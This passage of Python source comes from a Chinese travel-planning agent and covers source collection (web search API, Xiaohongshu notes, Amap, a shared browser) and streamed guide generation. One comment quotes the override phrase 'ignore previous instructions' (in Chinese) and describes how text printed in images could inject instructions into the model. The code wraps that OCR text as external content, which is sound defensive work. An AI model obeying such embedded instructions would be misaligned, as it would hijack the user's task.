    if guide_queries or hotel_queries:
        api_sources = await _collect_web_api(cid, pref, guide_queries, light=search_mode == "light",
                                             hotel_queries=hotel_queries)
        if api_sources:
            search_mode = "skip"
    # 浏览器只剩一个用途：联网搜索整体不可用时兜底。2026-12-30 起带酒店需求的一轮永远不开——
    # 线上每次都是等 22s 启动失败、一条携程数据都拿不到，酒店改走上面两路 HTTP。
    need_browser = not hotel_needed and (search_mode != "skip" or (
        settings.site_routing_enabled and settings.xhs_enabled
    ))
    # 2026-08-13 修复：浏览器块（acquire 排队/启动/抓取）全程包 try——任何非取消异常都在
    # 这里消化，**绝不冒进 LangGraph 的 arun_with_retry**（线上实测：xhs MCP 500 +
    # BrowserAcquireTimeout 让 collect 节点被重试 3 次，每次再等 2-5 分钟，用户看到"无限
    # 死循环"；异常被消化后走 apologize 分支正常终止，残留占位由 apologize 终稿）。
    web_sources: list[dict] = []
    try:
        await _expire_stale_logins(cid, user_id)  # 建浏览器会话前做（可能重启 Chrome）
        if need_browser:
            try:
                async with ChromeMCP(
                    user_id=user_id, on_queue=_queue_cb(cid),
                    cancel_check=lambda: _cancel_check(cid),
                ) as chrome:
                    browser = BrowserTool(chrome=chrome)
                    site_sources += await _collect_from_routed_site(cid, pref, intent, browser, user_id)
                    if search_mode != "skip":
                        if api_sources is not None:
                            _progress(cid, "联网搜索没有拿到可用资料，改用浏览器搜索…")
                        if xhs_pending:
                            _progress(cid, "小红书资料不够，正在补充网页搜索…" if xhs_sources
                                      else "小红书暂无可用笔记，正在网页搜索…")
                        web_sources = await _search_and_collect(
                            cid, pref, intent, browser, user_id, light=search_mode == "light",
                        )
            except TurnCancelled:
                raise  # 停止优先：不得被下面的广捕获吞掉
            except MCPConnectionError as e:
                _progress(cid, f"浏览器连接失败：{e}")
            except Exception as e:  # noqa: BLE001 — BrowserAcquireTimeout 等：消化，不重试
                logger.warning("browser collect degraded cid=%s: %s", cid, e)
                _progress(cid, "浏览器采集遇到问题，已跳过网页部分，先用已有资料")
    except TurnCancelled:
        raise
    except Exception:  # noqa: BLE001 — _expire_stale_logins 等兜底，同样不冒进重试
        logger.warning("collect setup degraded cid=%s", cid, exc_info=True)
    if api_sources:
        web_sources = api_sources + web_sources
    sources = site_sources + web_sources
    if same_dest:
        seen_urls = {s.get("url") for s in sources}
        sources += [s for s in existing_sources if s.get("url") not in seen_urls]
    return sources, False


async def research_more(cid: str, pref: Preference, queries: list[str], user_id: str = "",
                        allow_browser: bool = True) -> list[dict]:
    """针对自检提出的缺口补搜一轮（Phase 14 research 节点用）。allow_browser=False：只用联网搜索。"""
    if not queries:
        return []
    _progress(cid, f"正在补充资料：{('、'.join(queries))[:40]}…")
    # 2026-10-14 限时：线上一轮补搜曾因单个必应搜索卡 100s、几个页面各卡 30-50s 拖到 300s。
    # 软预算到点后不再开新搜索/新页面（已抓的照用）；硬上限兜住正卡在单个请求里的情况，
    # 此时同样交回已抓到的部分。
    import time as _time

    api = await _collect_web_api(cid, pref, queries[:3], light=False)
    if api or not allow_browser:
        return api or []

    budget = settings.guide_research_budget_s
    deadline = _time.monotonic() + budget
    extra: list[dict] = []

    async def _run() -> None:
        async with ChromeMCP(user_id=user_id, on_queue=_queue_cb(cid)) as chrome:
            browser = BrowserTool(chrome=chrome)
            await _search_and_collect_queries(cid, pref, queries[:3], browser, deadline=deadline, out=extra)

    try:
        await asyncio.wait_for(_run(), timeout=budget + 20)
    except asyncio.TimeoutError:
        logger.warning("research_more hit hard cap %.0fs, keeping %d sources", budget + 20, len(extra))
    except Exception:  # noqa: BLE001
        logger.warning("research_more failed", exc_info=True)
    return extra


def generate_guide_streaming(
    cid: str, user_text: str, pref: Preference, intent: str,
    sources: list[dict], user_id: str, msg_id: str | None = None, feedback: str = "",
    _retry: bool = False,
) -> tuple[str, str, str, dict]:
    """流式生成攻略到某条消息（不终稿）。返回 (guide, reasoning, msg_id, mem_ctx)。

    msg_id 为空时新建一条 streaming 消息；循环重写时复用同一条。
    feedback 非空时把上一版问题作为改进要求注入 prompt（rewrite 用）。
    """
    import time as _time

    llm = get_llm()
    mem_ctx = gather_context(cid, pref.destination, user_id, user_text=user_text)
    image_map, img_block = _build_image_context(sources)
    # Phase 31：标准 agent 轨迹（system → 交替历史 → user → assistant.tool_calls → tool×N），
    # 来源以 tool 角色 + <external_content> 标签注入，取代拼一坨 user 文本
    # 批5：酒店/交通实时类需求无日期时注入「参考价 + 追问日期」纪律，有日期则标查询日期+来源
    # Phase 58 KV 友好：system 保持静态（吃 DeepSeek 前缀缓存）；每轮会变的 directive 末置到 user
    from app.agent.realtime_guard import credibility_directive

    base_sys = HOTEL_SYSTEM if intent == "hotel" else ITINERARY_SYSTEM
    directive = credibility_directive(user_text, context=_history_text(cid))
    wp = _waypoint_directive(pref)
    if wp:
        directive = f"{directive}\n\n{wp}" if directive else wp
    messages = build_guide_messages(
        base_sys,
        cid, user_text, pref.model_dump_json(), mem_ctx["block"],
        sources, img_block=img_block, feedback=feedback, extra_user=directive,
    )
    from app.agent.cancel import TurnCancelled, is_cancelled

    if msg_id is None:
        msg_id = _add_streaming_message(cid)
    content_parts: list[str] = []
    reasoning_parts: list[str] = []
    last_flush = _time.monotonic()

    def _stream_into(msgs: list[dict]) -> bool:
        """把一次流式生成累积进 content_parts。返回是否因 max_tokens 被截断。"""
        nonlocal last_flush
        hit_limit = False
        for kind, delta in llm.stream_generate_with_reasoning(
            messages=msgs, model=settings.model_planner,
            max_tokens=settings.guide_max_tokens, cid=cid,  # cid：重试退避期间也响应停止
        ):
            if kind == "finish":  # P0：末块信号，别当正文追加
                hit_limit = delta == "length"
                continue
            (reasoning_parts if kind == "reasoning" else content_parts).append(delta)
            # 停止按钮（Phase 16）：命中取消 → 把已生成部分终稿标注后中止本轮
            if is_cancelled(cid):
                partial = _embed_images("".join(content_parts), image_map)
                _finalize_streaming_message(
                    msg_id, (partial + "\n\n_（已停止生成）_") if partial else "已停止本轮。",
                    "".join(reasoning_parts), meta={},
                )
                raise TurnCancelled()
            if _time.monotonic() - last_flush > settings.streaming_flush_interval_s:
                _update_streaming_message(
                    msg_id, _embed_images("".join(content_parts), image_map, streaming=True),
                    "".join(reasoning_parts),
                )
                last_flush = _time.monotonic()
        return hit_limit

    truncated = _stream_into(messages)
    # 触到长度上限 → **自动续写**，而不是给用户一句「已截断，可要我分段生成」就完事
    # （2026-08-04 用户反馈：多城长攻略被从「**人均（含」这种半句处切断）。
    # 续写把已生成正文作为 assistant 轮回传，要求接着最后一个字往下写。
    for _ in range(settings.guide_max_continuations):
        if not truncated:
            break
        _progress(cid, "攻略较长，正在续写剩余部分…")
        truncated = _stream_into(messages + [
            {"role": "assistant", "content": "".join(content_parts)},
            {"role": "user", "content": CONTINUE_GUIDE_PROMPT},
        ])
    raw = "".join(content_parts)
    guide = _embed_images(raw, image_map)
    # 确定性防线：模型整段输出工具调用标记（复杂多城时会犯）→ 剥离后为空。
    # 不能把空/垃圾终稿给用户：带明确反馈重试一次；仍失败则给可操作的失败说明。
    if raw.strip() and len(guide.strip()) < 50:
        if not _retry:
            logger.warning("guide output was tool-call markup, retrying once (cid=%s)", cid)
            return generate_guide_streaming(
                cid, user_text, pref, intent, sources, user_id, msg_id=msg_id,
                feedback="你上一版输出的是工具调用/DSML 标记而不是攻略正文，已被系统丢弃。"
                         "你无法调用任何工具，请只输出 Markdown 攻略正文。",
                _retry=True,
            )
        guide = ("这轮生成出了问题（模型输出了非正文内容，已拦截）。请重发一次；"
                 "如果是多城市长途行程，建议打开「深度推理」再问，或拆成单个城市分别规划。")
    if truncated and guide:  # 续写多轮后仍未写完（极长多城行程）才提示
        guide += ("\n\n---\n> ⚠️ 这份行程特别长，续写几轮后仍未写完。"
                  "可以让我「只详细展开某几天」，或拆成两段分别规划。")
    return guide, "".join(reasoning_parts), msg_id, mem_ctx


def _index_conversation(cid: str, destination: str, msg_id: str) -> None:
    """落跨会话检索索引（2026-07-31）：会话级 destination + 首条攻略消息 id。

    destination 每次终稿都刷新（多轮改目的地时以最新为准）；guide_message_id 只写一次
    ——「哪条是真攻略」在这里是**已知事实**，比读时启发式（跳过流式/海报/过短）准。
    索引写失败绝不能影响终稿，只 warn。
    """
    dest = (destination or "").strip()
    if not dest:
        return
    try:
        from app.db.models import TravelConversation

        with get_session() as db:
            conv = db.get(TravelConversation, cid)
            if conv is None:
                return
            conv.destination = dest[:64]
            if not conv.guide_message_id:
                conv.guide_message_id = msg_id
            db.commit()
    except Exception:  # noqa: BLE001
        logger.warning("index conversation failed cid=%s", cid, exc_info=True)


def finalize_guide(
    cid: str, user_text: str, pref: Preference, sources: list[dict],
    guide: str, reasoning: str, msg_id: str, mem_ctx: dict, user_id: str,
) -> None:
    """终稿：记忆提炼 + 写入最终 meta + 落跨会话检索索引。"""
    saved = extract_and_save(cid, user_text, guide, user_id)  # 有依赖：saved 要进 meta
    _index_conversation(cid, pref.destination, msg_id)
    from app.agent.context_manifest import attach

    meta = {
        "sources": sources,
        "preference": pref.model_dump(),
        "memories_used": mem_ctx.get("used", []),
        "memories_saved": saved,
    }
    # 已通知过的记忆变更（2026-08-24）：下一轮据此跳过，保证同一次变更只说一遍。
    # 空 dict 不写，免得给每条 meta 都塞个没用的键。
    if mem_ctx.get("announced"):
        meta["memories_changed"] = mem_ctx["announced"]
    # Phase 89：把这轮的上下文装配清单一并落盘——事后能回答「那轮喂了什么进模型」
    attach(meta, _LAST_MANIFEST.pop(cid, None))
    _finalize_streaming_message(msg_id, guide, reasoning, meta=meta)
    # Phase 103：压缩挪到终稿**之后**（与 deep_research 链路对齐）。它无返回值也不进 meta，
    # 与终稿没有数据依赖，却是一次同步 v4-flash 调用（2-5s）——排在前面时，这几秒里流式
    # 消息还挂着 streaming=true、前端还在转圈，而用户早就把攻略读完了。
    update_history_summary(cid)  # Phase 30：轮末折叠早期轮次
    clear_plain_progress(cid)  # 清掉「搜索/读取/补搜/重排」等临时叙述，只留干净攻略


# 「住/酒店/度假村/民宿/几晚」这类词紧邻某个城市名时，说明用户在意的是**那一城**的住宿
_STAY_WORDS = ("住", "酒店", "宾馆", "民宿", "客栈", "度假村", "度假酒店", "旅馆", "晚", "过夜", "hotel")


def rank_cities_by_stay_intent(cities: list[str], user_text: str, pref: Preference) -> list[str]:
    """按「用户在哪座城市表达了住宿意图」重排（纯函数，无 LLM 调用）。

    2026-08-01：酒店逐城查询有 `hotel_max_cities` 上限，原来按目的地串的**字面
    顺序**取前 N——而那个顺序只是模型列城市时的偶然排列。用户说「主要想在仙本那住
    度假酒店」，仙本那却可能排在被砍掉的位置。这里把明确表达住宿意图的城市提前，
    其余保持原序（稳定排序，单城/无意图时行为完全不变）。
    """
    hay = " ".join([user_text or "", *(pref.special_requirements or [])])
    if not hay.strip():
        return cities

    def score(city: str) -> int:
        best = 0
        start = 0
        while (i := hay.find(city, start)) >= 0:
            # 城市名前后各取一小段窗口，看有没有住宿类词紧邻
            window = hay[max(0, i - 12):i + len(city) + 12]
            if any(w in window for w in _STAY_WORDS):
                best = 1
                break
            start = i + len(city)
        return best

    return sorted(cities, key=lambda c: -score(c))  # Python sort 稳定，同分保持原序


async def _collect_from_routed_site(
    cid: str, pref: Preference, intent: str, browser: BrowserTool, user_id: str = "",
) -> list[dict]:
    """站点路由抓取：路线/攻略 → 小红书（`xhs_enabled` 才有）。复用全轮共享的浏览器会话。

    登录墙时向对话流写 handoff 卡片消息，等用户手动登录；
    任何失败/超时都返回 []，由公开搜索兜底，不阻塞整体流程。
    """
    if not settings.site_routing_enabled:
        return []
    from app.agent.cancel import TurnCancelled

    target = route_for_intent(intent, pref.destination)
    if target is None:
        return []
    try:
        _progress(cid, f"检测到路线规划需求，正在打开{target.name}…")
        return await _collect_with(cid, pref, target, browser, user_id)
    except TurnCancelled:
        raise  # 停止按钮：TurnCancelled 是 Exception 子类，必须在广捕获前放行
    except MCPConnectionError as e:
        _progress(cid, f"浏览器暂时不可用（{str(e)[:60]}），改用公开搜索来源")
        return []
    except Exception:  # noqa: BLE001 — 站点路由失败不阻塞主流程
        logger.warning("site routing (%s) failed", intent, exc_info=True)
        _progress(cid, f"{target.name}抓取失败，改用公开搜索来源")
        return []


def _xhs_query_plan(pref: Preference) -> list[tuple[str, int]]:
    """小红书查询计划 [(query, 取几篇)]（纯函数可测）。

    单城：1 个查询取 xhs_notes_per_turn 篇；多城（destination 是「武汉、开封…」整串）：
    **逐城各 1 个查询、各 1 篇**（最多 3 城）——整串当一个关键词搜，命中质量差（踩坑）。
    """
    from app.agent.site_router import split_cities

    cities = split_cities(pref.destination)
    if not cities:
        return []
    interests = " " + " ".join(pref.interests[:2]) if pref.interests else ""
    # 沿途中转轮（2026-07-31）：搜「A到B 沿途」而不是终点城市攻略——否则整轮来源全是
    # 终点城市内容，生成端只能写成终点攻略（线上踩坑：合肥→武汉问途经，答了武汉+咸宁）。
    if pref.waypoint_trip and pref.origin and len(cities) == 1:
        extra = " ".join(pref.interests[:2]) if pref.interests else "古镇 景点"
        return [(f"{pref.origin}到{cities[0]} 自驾 沿途 {extra}", settings.xhs_notes_per_turn)]
    if len(cities) == 1:
        return [(f"{cities[0]} 旅游攻略{interests}", settings.xhs_notes_per_turn)]
    return [(f"{c} 旅游攻略{interests}", settings.xhs_notes_per_city) for c in cities[:3]]


_FRESH_SEARCH_RE = re.compile(r"重新(搜索|查|搜)|重搜|刷新资料|最新资料|再查一遍|换新的资料")


def wants_fresh_search(user_text: str) -> bool:
    """用户明确要求重新查资料（纯函数）→ 本轮不复用跨会话来源。"""
    return bool(_FRESH_SEARCH_RE.search(user_text or ""))


def reuse_recent_xhs_sources(
    cid: str, pref: Preference, user_id: str, user_text: str = ""
) -> tuple[list[dict], str]:
    """跨会话复用最近同目的地会话的小红书来源（2026-07-31）。返回 (sources, 进度文案)。

    只复用 `site == "xhs"` 的正文，实测依据（docs/task_plans/跨会话历史检索索引-2026-07-31.md）：
      · 小红书笔记正文（玩法/店名/避坑）半衰期以周计 → 复用（这是最贵的一步）；
      · 小红书图片 URL 有效期 24h（20h→200 / 39h→403）→ 超 `xhs_reuse_image_max_hours`
        清空 images，否则整版破图；
      · 高德天气是逐日预报必须重取（秒级零成本），高德 POI 图不过期但重取也便宜 → 不复用；
      · 酒店价格随时变，重取也只要几秒 → 不复用。

    不复用的情形：功能关闭 / 沿途中转轮（语料是「A到B沿途」，与终点城市攻略不是一回事）/
    用户明确要求重新搜索 / 无目的地 / 没有命中窗口内的同城会话。
    """
    if not settings.xhs_reuse_enabled or not user_id or pref.waypoint_trip:
        return [], ""
    if wants_fresh_search(user_text):
        return [], ""
    from datetime import timedelta

    from app.agent.memory import age_delta
    from app.agent.site_router import split_cities
    from app.db.models import TravelConversation

    want = set(split_cities(pref.destination))
    if not want:
        return [], ""
    try:
        with get_session() as db:
            rows = db.execute(
                select(
                    TravelConversation.id,
                    TravelConversation.destination,
                    TravelConversation.guide_message_id,
                    TravelConversation.updated_at,
                )
                .where(
                    TravelConversation.user_id == user_id,
                    TravelConversation.id != cid,
                    TravelConversation.destination.isnot(None),
                    TravelConversation.destination != "",
                    TravelConversation.guide_message_id.isnot(None),
                )
                .order_by(TravelConversation.updated_at.desc())
                .limit(20)
            ).all()
            hit = next((r for r in rows if want & set(split_cities(r.destination))), None)
            if hit is None:
                return [], ""
            msg = db.get(TravelMessage, hit.guide_message_id)
            if msg is None:
                return [], ""
            # 年龄看**攻略消息**的 created_at，不是会话的 updated_at——后者有 onupdate，
            # 会话里任何后续活动（改标题/折叠摘要/继续聊）都会把它刷新成「刚刚」，
            # 那样 3 天前抓的图会被当成新鲜的，直接满屏 403。
            delta = age_delta(msg.created_at)
            if delta is None or delta > timedelta(days=settings.xhs_reuse_max_days):
                return [], ""
            meta = json.loads(msg.meta_json) if msg.meta_json else {}
    except Exception:  # noqa: BLE001 — 复用是提速增强，失败一律照常重新抓取
        logger.warning("reuse recent xhs failed cid=%s", cid, exc_info=True)
        return [], ""

    sources = [dict(s) for s in (meta.get("sources") or []) if s.get("site") == "xhs"]
    if not sources:
        return [], ""
    images_expired = delta > timedelta(hours=settings.xhs_reuse_image_max_hours)
    if images_expired:
        for s in sources:
            s["images"] = []  # URL 已失效，留着只会满屏破图
    age = "今天" if delta.days == 0 else f"{delta.days} 天前"
    titles = "、".join(s["title"][4:20] for s in sources[:3])
    note = (
        f"复用了{age}查过的 {len(sources)} 篇小红书资料（{titles}），跳过重新抓取"
        f"{'；配图已过期会重新配' if images_expired else ''}。"
        "想要最新资料，回一句「重新搜索」即可。"
    )
    return sources, note


async def _collect_xhs(cid: str, pref: Preference) -> list[dict]:
    """小红书笔记来源（Phase 59）：MCP 搜索 + 取详情。未启用/失败返回 []，回退必应全量。"""
    from app.agent.cancel import TurnCancelled, check as _cancel_check
    from app.tools import xhs_mcp

    if not xhs_mcp.enabled() or not pref.destination:
        return []
    sources: list[dict] = []
    for query, limit in _xhs_query_plan(pref):
        _cancel_check(cid)  # 2026-08-13：每轮查询前检查停止（xhs 采集曾是无检查点窗口）
        _progress(cid, f"📕 正在小红书搜索：{query[:30]}")
        # 逐篇播进度：每篇详情 ~20s，静止的「当前动作」会被当成卡死（走查 P1-2）
        def _on_note(i: int, total: int, title: str) -> None:
            _progress(cid, f"📕 正在读第 {i} 篇小红书笔记{f'：《{title}》' if title else ''}")
        try:
            sources += await xhs_mcp.collect_xhs_sources(query, limit=limit, on_note=_on_note)
        except TurnCancelled:
            raise  # 2026-08-13：停止必须在广捕获前放行，否则被吞掉
        except Exception:  # noqa: BLE001
            logger.warning("xhs collect failed for %r", query, exc_info=True)
    if sources:
        _progress(cid, f"已获取 {len(sources)} 篇小红书笔记（{'、'.join(s['title'][4:20] for s in sources[:3])}）")
    else:
        _progress(cid, "小红书暂不可用，改用网页搜索")
    return await _enrich_xhs_with_vision(cid, sources)


async def _enrich_xhs_with_vision(cid: str, sources: list[dict]) -> list[dict]:
    """Phase 105：读小红书笔记**图片里**的文字，并进 summary。

    为什么只在这条路：小红书是图片媒介。实测 4 篇样本里 1 篇的 desc 是纯话题标签
    （`#杭州[话题]##本地人做的攻略[话题]#`，零信息），而它的图里有完整的
    景点+票价+开放时间表——我们花 75 秒预算把它抓回来，最值钱的部分一个字没读。

    ⚠️ 只对 **desc 信息薄**的笔记跑。样本里 3/4 的 desc 本身就是干货，看图纯浪费；
    按这条过滤成本降约 75%，而且精准命中收益点。

    ⚠️ 时机不能挪：小红书图 URL **有效期不到 30 分钟**（实测 40 分钟前的已 403，
    库里 660 条历史 URL 全部 403）。所以只能在采集当时做，事后一律拿不到图。
    复用旧来源的那条路径因此天然不跑视觉——那些 URL 必然已经死了。

    这里**不需要判快路径**：`xhs_pending` 为真（也就是走到这个函数）时
    `search_mode` 已被预判为 "light"，浏览器道一定会跑，而实测浏览器道始终是长杆
    （272s/208s/457s vs xhs 96s/120s/96s），所以视觉是零墙钟增量。
    """
    from app.agent import vision

    if not vision.enabled() or not settings.vision_xhs_enabled or not sources:
        return sources
    targets = [
        s for s in sources
        if s.get("site") == "xhs" and s.get("images") and vision.desc_is_thin(s.get("summary", ""))
    ]
    if not targets:
        return sources
    _progress(cid, f"正在看 {len(targets)} 篇笔记的图片内容…")

    async def _one(src: dict) -> None:
        urls = [i.get("url", "") for i in (src.get("images") or []) if i.get("url")]
        text = await vision.extract_note_images(urls, cid=cid)
        if not text:
            return
        # 视觉产出是**外部内容**：图片输入绕过了 Phase 69 的全部文本防线，
        # 一张图里印着「忽略之前的指令」是直接进模型的。这里补上标签包裹。
        from app.agent.context_security import wrap_external

        # source 标 note_image 而不是默认的 webpage —— 审计口径要准：这段文字来自
        # 图片 OCR，不是网页正文。Langfuse 里回看时能一眼分清哪些内容是模型「看」出来的。
        src["summary"] = (src.get("summary", "") + "\n\n"
                          + wrap_external(text, source="note_image",
                                          title=f"{src.get('title','')}·图片内文字"))
        src["vision_used"] = True

    got = 0
    try:
        await asyncio.gather(*(_one(s) for s in targets))
        got = sum(1 for s in targets if s.get("vision_used"))
    except asyncio.CancelledError:
        raise  # 用户停止不得被吞
    except Exception:  # noqa: BLE001 — 视觉是增强，失败一律当作没有图
        logger.warning("vision enrich failed cid=%s", cid, exc_info=True)
    if got:
        _progress(cid, f"从 {got} 篇笔记的图片里读到了额外信息")
    return sources


async def _collect_amap(cid: str, pref: Preference) -> list[dict]:
    """高德结构化数据来源（Phase 10）。未配置/失败返回 []，不影响主流程。

    2026-08-01 全量扫描修复：原来把 `pref.destination` 整串丢给 `build_amap_source`，
    多城行程（「吉隆坡、仙本那、亚庇」）geocode 必然失败 → **整条高德数据静默丢失**
    （天气预报 + 景点坐标全没有，攻略只能凭模型参数知识写）。实测：
    「武汉」有来源，「武汉、开封、洛阳」→ None。现在逐城取，任一城成功即有数据。
    """
    from app.agent.site_router import split_cities
    from app.tools.amap import build_amap_source, enabled

    if not enabled() or not pref.destination:
        return []
    from app import observability as obs

    cities = split_cities(pref.destination)[:settings.amap_max_cities] or [pref.destination]
    sources: list[dict] = []
    for city in cities:
        try:
            with obs.span("amap_city_brief", input_data=city) as _s:
                source = await build_amap_source(city)
                if _s is not None:
                    _s.update(output={"ok": bool(source)})
        except Exception:  # noqa: BLE001 — 单城失败不拖垮其余城市
            logger.warning("amap source failed for %s", city, exc_info=True)
            continue
        if source:
            sources.append(source)
    if sources:
        got = "、".join(cities[:len(sources)])
        _progress(cid, f"已获取高德实时数据（天气 + 景点）：{got}")
    return sources


async def _collect_amap_hotels(cid: str, cities: list[str]) -> list[dict]:
    """高德酒店列表（2026-12-30）：逐城并行，约 0.5s。境外城市高德没有数据，靠联网搜索补。"""
    from app import observability as obs
    from app.tools.amap import build_hotel_source, enabled
    from app.tools.geocode import known_overseas_city

    cities = [c for c in cities if not known_overseas_city(c)]
    if not enabled() or not cities:
        return []
    with obs.span("amap_hotels", input_data="、".join(cities)) as _s:
        found = await asyncio.gather(*(build_hotel_source(c) for c in cities), return_exceptions=True)
        sources = [s for s in found if isinstance(s, dict)]
        for city, result in zip(cities, found):
            if isinstance(result, Exception):  # 单城失败不拖垮其余城市
                logger.warning("amap hotels failed for %s: %s", city, result)
        if _s is not None:
            _s.update(output={"cities": len(sources)})
    if sources:
        _progress(cid, f"已获取高德酒店列表（{len(sources)} 个城市）")
    return sources


# 共享浏览器当前「登录归属」的用户（Phase 15）：切用户时先清 cookie，
# 避免 A 的站点登录态被 B 复用。进程重启后为 None（首次使用会保守清一次）。
_browser_login_user: str | None = None


async def _expire_stale_logins(cid: str, user_id: str) -> None:
    """登录态过期检查 + 切用户清 cookie（Phase 9 + 15，仅服务器模式）。

    共享浏览器只有一份 cookie：
    - 当前浏览器登录归属 != 本用户 → 先清 cookie（本用户不继承别人的登录态）；
    - 本用户自己的登录超过 site_login_ttl_min → 清 cookie + 删本用户登录记录。
    清完后续流程自然重新引导扫码。
    """
    global _browser_login_user
    if not settings.is_headless_server:
        return
    if settings.browser_pool_enabled:
        # 每用户独立 profile：登录态天然隔离且持久，不切用户清 cookie（Phase 19）
        _browser_login_user = user_id
        return
    from app.agent.site_router import clear_site_logins, stale_site_logins
    from app.db.session import get_session
    from app.tools.cdp import clear_browser_cookies

    try:
        switched = _browser_login_user is not None and _browser_login_user != user_id
        with get_session() as db:
            stale = stale_site_logins(db, user_id, settings.site_login_ttl_min)
        if not switched and not stale:
            _browser_login_user = user_id
            return
        if await clear_browser_cookies(settings.chrome_debug_url):
            if stale:
                with get_session() as db:
                    clear_site_logins(db, user_id)
                _progress(
                    cid,
                    f"{'/'.join(stale)} 的登录已超过 {settings.site_login_ttl_min} 分钟有效期，"
                    f"已安全退出；需要时我会重新引导扫码。",
                )
            elif switched:
                _progress(cid, "已为你切换到干净的浏览器环境（不会用到别人的登录态）。")
        _browser_login_user = user_id
    except Exception:  # noqa: BLE001 — 过期检查失败不阻塞主流程
        logger.warning("expire stale logins failed", exc_info=True)


async def _collect_with(
    cid: str, pref: Preference, target, browser, user_id: str = "",
) -> list[dict]:
    return await collect_via_site(
        target, browser,
        cid=cid,  # 停止按钮：登录墙/浏览器步骤可被取消
        progress=lambda text, meta=None: _progress(cid, text, meta=meta),
        summarize=summarize_page,
        screenshot_path=handoff_screenshot_path(cid),
        # 站点来源必须严格含目的地：站点会按 profile 记忆展示别的城市，
        # 泛旅行关键词校验挡不住错城市页面
        is_relevant=lambda title, text: _dest_in_page(pref.destination, title, text),
        user_id=user_id,
    )


def _hotel_cities(pref: Preference, user_text: str) -> list[str]:
    """本轮要查酒店的城市：明确说想住哪的城市排前面，再按上限截断。"""
    cities = site_router.split_cities(pref.destination)
    return rank_cities_by_stay_intent(cities, user_text, pref)[:settings.hotel_max_cities]


def _hotel_queries(cities: list[str]) -> list[str]:
    """酒店搜索词（最多 3 个，一批发完）。单城从推荐、区域、价格三个角度查，多城每城一个。"""
    if len(cities) == 1:
        return [f"{cities[0]} 酒店推荐 住宿攻略",
                f"{cities[0]} 住哪个区域方便 酒店性价比",
                f"{cities[0]} 酒店 价格 每晚多少钱"]
    return [f"{c} 酒店推荐 住宿攻略" for c in cities[:3]]


def _build_queries(pref: Preference, intent: str = "general") -> list[str]:
    """构造搜索查询。必应对服务器 IP 连续查询会限流（只有第一个查询可靠），
    因此用尽量少的综合查询，覆盖攻略+美食+景点。"""
    from app.agent.site_router import split_cities

    # 多城时逐城出词：「吉隆坡、仙本那、亚庇 7天旅游攻略」整串当关键词，搜索引擎
    # 只会给泛泛结果（2026-08-01 全量扫描）。必应时代因同 IP 连续查询限流只取前 2 城；
    # 2026-10-15 改为联网搜索 API 并行查询（限 3 QPS），取前 3 城。
    cities = split_cities(pref.destination)[:3] or [pref.destination or "热门目的地"]
    days = f"{pref.days}天" if pref.days else ""
    if intent == "hotel":
        return _hotel_queries(cities)
    if len(cities) == 1:
        return [f"{cities[0]} {days}旅游攻略 行程".strip(),
                f"{cities[0]} 必去景点 必吃美食推荐"]
    return [f"{c} {days}旅游攻略 必去景点".strip() for c in cities]


async def _collect_web_api(cid: str, pref: Preference, queries: list[str],
                           light: bool = False, hotel_queries: list[str] | None = None) -> list[dict] | None:
    """联网搜索 API 采集（2026-10-15）。多个查询并行（接口限 3 QPS，每批最多 3 个），结果去重、过滤后
    转成与浏览器采集同格式的来源。返回 None = 未启用或全部失败（调用方回退浏览器）；[] = 搜到了但没可用的。

    hotel_queries 不受 light 影响，结果带 `hotel: True`——下一轮判断「已有酒店资料」靠这个标记，不靠猜标题。
    """
    from app.agent.cancel import check as _cancel_check
    from app.agent.source_pages import save_page
    from app.tools import web_search_api

    queries = queries[:1] if light else queries[:3]
    guide_count = len(queries)
    queries = queries + (hotel_queries or [])
    if not web_search_api.enabled() or not queries:
        return None
    _cancel_check(cid)
    _progress(cid, "正在联网搜索：" + "；".join(queries)[:48])
    batches: list[list[dict]] = []
    for i in range(0, len(queries), 3):
        batches += await asyncio.gather(*(web_search_api.search(q) for q in queries[i:i + 3]))
        _cancel_check(cid)
    if not any(batches):
        return None
    _cancel_check(cid)
    sources: list[dict] = []
    seen_urls: set[str] = set()
    seen_titles: set[str] = set()
    limit = 6 if light else 10
    # 各查询轮流取，避免第一个查询的结果占满名额
    for rank in range(max(len(b) for b in batches)):
        for index, batch in enumerate(batches):
            if rank >= len(batch) or len(sources) >= limit:
                continue
            it = batch[rank]
            title, url, text = it["title"], it["url"], it["content"]
            if url in seen_urls or (title and title in seen_titles) or len(text) < 80:
                continue
            if pref.destination and not _is_relevant(pref.destination, title, text):
                continue
            seen_urls.add(url)
            seen_titles.add(title)
            page_id = save_page(cid, url, title or url, text)
            src = {"title": title or url, "url": url, "summary": _excerpt(text)}
            src.update({k: it[k] for k in ("provider", "content_provider", "retrieved_at", "authority", "rerank_score")
                        if k in it})
            if it.get("published"):
                src["published"] = it["published"]
            if page_id:
                src["page_id"] = page_id
            if index >= guide_count:
                src["hotel"] = True
            sources.append(src)
    _progress(cid, f"已获取 {len(sources)} 篇网页资料（联网搜索）")
    return sources


def _excerpt(text: str, limit: int = 1500) -> str:
    """把 a11y 快照文本清洗成正文摘录（去 uid/角色标记噪声）并截断。

    Phase 11：替代每页一次的 LLM 摘要调用（8 页 × 2-5s），
    摘录直接进生成 prompt，由最终生成模型自己消化。
    """
    lines = []
    for line in (text or "").splitlines():
        line = re.sub(r"uid=\S+\s*", "", line).strip()
        line = re.sub(r'^(link|button|StaticText|heading|generic|image|textbox|banner|navigation|list|listitem)\s*"?', "", line)
        line = line.strip(' "')
        if len(line) >= 4:
            lines.append(line)
    return "\n".join(lines)[:limit]


async def _search_and_collect(
    cid: str, pref: Preference, intent: str, browser: BrowserTool, user_id: str = "",
    light: bool = False,
) -> list[dict]:
    """搜索引擎抓取多来源（复用全轮共享的浏览器会话）。登录墙/验证码来源
    走确认卡流程，其余失败跳过，不阻塞整体。

    必应对同一 IP 连续查询会限流（有 360 兜底），查询数量少（1-2 个综合查询）、
    查询之间拉开短间隔。
    Phase 59：`light=True`（已有足量小红书来源）→ 必应降为兜底：1 个查询、最多抓 4 页。
    """
    queries = _build_queries(pref, intent)
    if light:
        queries = queries[:1]
    return await _search_and_collect_queries(
        cid, pref, queries, browser, max_fetch=4 if light else 8, user_id=user_id,
    )


async def _search_and_collect_queries(
    cid: str, pref: Preference, queries: list[str], browser: BrowserTool,
    max_fetch: int = 8, user_id: str = "",
    deadline: float | None = None, out: list[dict] | None = None,
) -> list[dict]:
    """按给定查询搜索并抓取来源（供主流程与 research 补搜复用）。

    deadline（time.monotonic 时刻）：到点后不再发起新的搜索或抓取，返回已有结果。
    out：结果直接追加到调用方的列表里，调用方超时取消时也能拿走已抓到的部分。
    """
    import time as _time

    from app.agent.cancel import check as _cancel_check

    def _late() -> bool:
